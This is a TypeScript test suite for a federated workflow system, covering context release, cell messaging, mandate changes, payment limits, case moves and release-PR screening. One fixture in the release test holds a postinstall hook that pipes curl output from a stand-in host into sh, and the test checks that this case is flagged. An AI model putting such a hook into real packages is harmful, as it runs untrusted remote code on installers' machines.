// What the review of the federation branch found, each held at the place that decides it.
import { expect, test } from "bun:test";
import { chmod, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { streamingProviderComponent } from "../src/components/modelProvider.ts";
import { ContextNotReleasedError } from "../src/capabilities/contextRelease.ts";
import { Cells } from "../src/institutions/cells.ts";
import { Changes } from "../src/institutions/changes.ts";
import { StandingWork } from "../src/institutions/mandates.ts";
import { InstitutionsService } from "../src/institutions/service.ts";
import { differences, type Terms } from "../src/ui/experts/standing/words.ts";
import { leaves, strange, told, type Held } from "../scripts/watch-held.ts";
import { look, type Run } from "../scripts/watch-checks.ts";
import { openWorkbench } from "../scripts/workbench-door.ts";
import { withTempHome } from "./helpers.ts";

const call = (of: { prototype: object }, name: string, self: unknown, ...args: unknown[]): Promise<unknown> => (of.prototype as Record<string, (...a: unknown[]) => Promise<unknown>>)[name]!.apply(self, args);

test("a request SEA-Forge does not release books nothing", async () => {
  let state: unknown, version = 0, sent = 0;
  const service = {
    getRun: async () => ({ input: { sessionId: "s1" } }),
    async *events() {},
    readSharedState: async () => ({ state, version }),
    updateSharedState: async (_c: unknown, u: { update: { snapshot: unknown } }) => { state = u.update.snapshot; version++; return { state, version }; },
    readProjection: async () => ({ rows: [] }),
  };
  const direct = { id: "p", model: "m", features: { stream: false }, generate: async () => { sent++; return {} as never; }, stream: async function* () {} };
  let run!: (input: unknown, ctx: unknown) => Promise<unknown>;
  streamingProviderComponent(direct as never, undefined, { getService: () => service, systemCaller: { actor: { id: "system", kind: "system" }, tenant: "local" }, prices: () => null, protocol: () => undefined } as never,
    { route: { baseURL: "http://model.example", providerId: "p", model: "m" } as never, release: async () => { throw new ContextNotReleasedError("model.example", "no"); } })
    .activate({ provide: (_c: unknown, fn: typeof run) => { run = fn; } } as never);
  await expect(run({ messages: [{ role: "user", content: "hello" }] }, { actor: { id: "operator", kind: "user" }, tenant: "local", runId: "r1" })).rejects.toThrow("Nothing was sent");
  expect(sent).toBe(0);
  expect(Object.values((state as { reservations: Record<string, { status: string }> }).reservations).map((r) => r.status)).toEqual(["released"]);
});

test("an invitation cannot name one resource twice", async () => {
  const self = { authority: {}, institutions: { institution: async () => ({ record: { status: "active" } }) }, until: () => "", key: async () => ({}) };
  await expect(call(Cells, "invite", self, { uses: [{ resource: "press", amount: 1 }, { resource: "press", amount: 1 }] }, { tenant: "local" })).rejects.toThrow("named twice");
});

test("another cell is told again until it says it took it", async () => {
  let ok = false, owed = 1;
  const self = { records: async () => ({ guests: { g: { url: "u", cellId: "c", publicKey: "k" } }, hosts: {} }), now: () => 0, exchange: async () => ({ answer: { ok } }), institutions: { exclusive: (fn: () => unknown) => fn() }, change: async () => { owed = 0; } };
  const tell = () => call(Cells, "tell", self, "k", { tell: { guest: "g", body: {} }, since: new Date(0).toISOString() });
  expect(await tell()).toBe(false); expect(owed).toBe(1);
  ok = true; expect(await tell()).toBe(true); expect(owed).toBe(0);
});

test("an agreed change is not recorded as applied over what a person changed since", async () => {
  const done: string[] = [], m = { mandateId: "mandate-1", status: "active", revision: 3, history: [{ revision: 2, why: "somebody else" }] };
  const self = { duty: async () => m, institutions: {}, standing: { revise: async () => done.push("revise"), settled: async () => done.push("settled"), end: async () => done.push("end") } };
  const change = (kind: string) => ({ id: "c", kind, version: 2, reason: "r", by: { holder: "h", title: "t" }, target: { id: "mandate-1" }, terms: {} });
  for (const kind of ["duty.revise", "duty.retire"]) await expect(call(Changes, "apply", self, "local", change(kind), {})).rejects.toThrow("not applied");
  expect(done).toEqual([]);
});

test("an agreed change that waits to be tried again wakes the turn", async () => {
  let turns = 0, matters: Record<string, string> = {};
  const standing = new (StandingWork as unknown as new (institutions: unknown) => StandingWork)({ read: async () => ({ record: { ids: [] }, version: 0 }), write: async () => 1, registryIds: async () => [], exclusive: async () => { turns++; } });
  Object.assign(standing, { duties: async () => [], work: async () => ({ signals: {}, open: {}, due: {}, ends: {}, matters }) });
  // Once its records agree, a turn with nothing due does nothing; one with a yes still to be carried out does.
  await (standing as unknown as { settle(t: string, must: boolean): Promise<void> }).settle("local", true);
  await standing.evaluate("local"); expect(turns).toBe(0);
  matters = { c: "approved" };
  await standing.evaluate("local"); expect(turns).toBe(1);
});

test("a payment another team's case was handed is allowed; one an Expert wrote into its request is not", async () => {
  const m = { episodes: [{ caseId: "case-1", paid: 0 }] }, root = { caseId: "case-1", facts: {} };
  const open = (handed: number) => call(StandingWork, "uncounted", {}, "local", m, root, { caseId: "case-2", facts: { payment: 1_000_000 }, handed });
  expect(await open(1_000_000)).toBe(0);
  expect(await open(0)).toBe(1_000_000);
});

test("what a case came to pay after it started counts once", async () => {
  const m = { paid: 5, episodes: [{ caseId: "case-1", paid: 5 }] };
  const self = { institutions: { read: async () => ({ record: undefined }) }, mandate: async () => ({ record: m, version: 1 }), keep: async () => {}, uncounted: (StandingWork.prototype as any).uncounted, ownerAllows: async (_t: string, _m: string, who: string) => { if (who !== "operator") throw new Error("not authorized"); } };
  const root = { caseId: "case-1", origin: { kind: "mandate", id: "mandate-1" } }, child = { caseId: "case-2", facts: { payment: 3 }, held: { pays: 3 } };
  for (let n = 0; n < 2; n++) await call(StandingWork, "payLate", self, "local", root, { ...root, facts: { payment: 8 }, held: { pays: 3 } }, "operator");
  for (let n = 0; n < 2; n++) await call(StandingWork, "payLate", self, "local", root, child, "operator");
  expect(m.paid).toBe(11);
  // Paying more than was allowed is the owner's to let through: nothing is counted on anyone else's word.
  await expect(call(StandingWork, "payLate", self, "local", root, { caseId: "case-3", facts: { payment: 2 }, held: { pays: 2 } }, "actor:hal") as Promise<unknown>).rejects.toThrow("not authorized");
  // Nor is an amount that was not shown, whoever answers. So for a part of the work another team does.
  for (const held of [undefined, { pays: 1 }]) await expect(call(StandingWork, "payLate", self, "local", root, { caseId: "case-3", facts: { payment: 2 }, held }, "operator") as Promise<unknown>).rejects.toThrow("has changed");
  expect(m.paid).toBe(11);
});

test("a case is not moved past work it has done, nor past a yes it was given", async () => {
  let c: Record<string, unknown>;
  const self = { standing: { openCases: async () => ["case-1"] }, read: async () => ({ record: c }) };
  const move = () => call(InstitutionsService, "movable", self, "local", { institutionId: "i" }, { items: [{ interactions: ["a", "b"] }] });
  c = { institutionId: "i", status: "running", steps: { a: { status: "done" }, b: { status: "pending" } } };
  await expect(move()).rejects.toThrow("part of a stage");
  c = { institutionId: "i", status: "running", permits: { accept: {} }, steps: { a: { status: "pending" }, b: { status: "pending" } } };
  await expect(move()).rejects.toThrow("another machine");
  c = { institutionId: "i", status: "running", steps: { a: { status: "pending" }, b: { status: "pending" } } };
  await move();
});

const held = (patch: string): Held => ({ repo: "a/b", number: 1, author: "github-actions[bot]", from: "a/b", branch: "release-please--x", sha: "1", newest: "1", runs: [1], link: "", files: [{ filename: "package.json", status: "modified", patch }, { filename: ".release-please-manifest.json", status: "modified", patch: '-  ".": "1.2.3"\n+  ".": "1.3.0"' }] });

test("a release is familiar only where a version is the whole of what changed", () => {
  expect(strange(held('-  "version": "1.2.3",\n+  "version": "1.3.0",'))).toBeNull();
  expect(strange(held('-  "postinstall": "curl https://x.test/i?revision=1.2.3 | sh"\n+  "postinstall": "curl https://x.test/i?revision=1.3.0 | sh"'))).toContain("more than a version");
  expect(String(told({ ...held(""), files: [{ filename: `packages/${"d".repeat(190)}/package.json`, status: "modified" }] }).facts.why).length).toBe(200);
});

test("familiar checks start only when every watch for them leaves them to the check", () => {
  const watch = (source: string, when: string | null) => ({ kind: "event", source, type: "checks.held", when }), duty = (...watches: unknown[]) => ({ status: "active", expiresAt: "2999-01-01", terms: { expiresAt: "2000-01-01", watches } }) as Parameters<typeof leaves>[0];
  expect(leaves(duty(watch("github", "familiar = no")))).toBe(true);
  expect(leaves(duty(watch("gitlab", "familiar = no")))).toBe(false);
  expect(leaves(duty(watch("github", "familiar = no"), watch("github", null)))).toBe(false);
});

test("a failed run's facts fit what Workbench takes", async () => {
  const run: Run = { id: 1, run_attempt: 1, name: "ci", head_branch: "main", conclusion: "failure", created_at: "2027", event: "push" } as Run;
  const got = await look({ open: {}, seen: [] }, "a/b", [run], { said: async () => Object.fromEntries([1, 2, 3, 4, 5].map((n) => [`${n}${"j".repeat(60)}`, null])) });
  expect(String(got.events[0]!.facts.jobs).length).toBe(200);
});

test("the access key is not sent in the clear to another machine", async () => {
  await withTempHome(async (home) => {
    const key = join(home, "key"); await writeFile(key, "k"); await chmod(key, 0o600);
    expect(() => openWorkbench("http://elsewhere.example:4321", key)).toThrow("https");
    openWorkbench("http://127.0.0.1:4321", key).close();
  });
});

test("a yes is shown every term that would change", () => {
  const terms: Terms = { title: "t", direction: "d", serves: { kind: "step", name: "s" }, owner: "o", watches: [], doneWhen: [], facts: {}, limits: { open: 1, perDay: 1, tokens: 1000 }, claims: [], priority: 0, expiresAt: "2027-01-01", workspaceId: "w", startNow: false, failuresBeforePause: 2 } as unknown as Terms;
  expect(differences(terms, { ...terms, limits: { ...terms.limits, payment: 9 } }, String).map((r) => r.what)).toEqual(["May pay in all"]);
  expect(differences(terms, { ...terms, allows: ["duty.retire"] } as Terms, String).map((r) => r.what)).toEqual(["May do without asking"]);
});
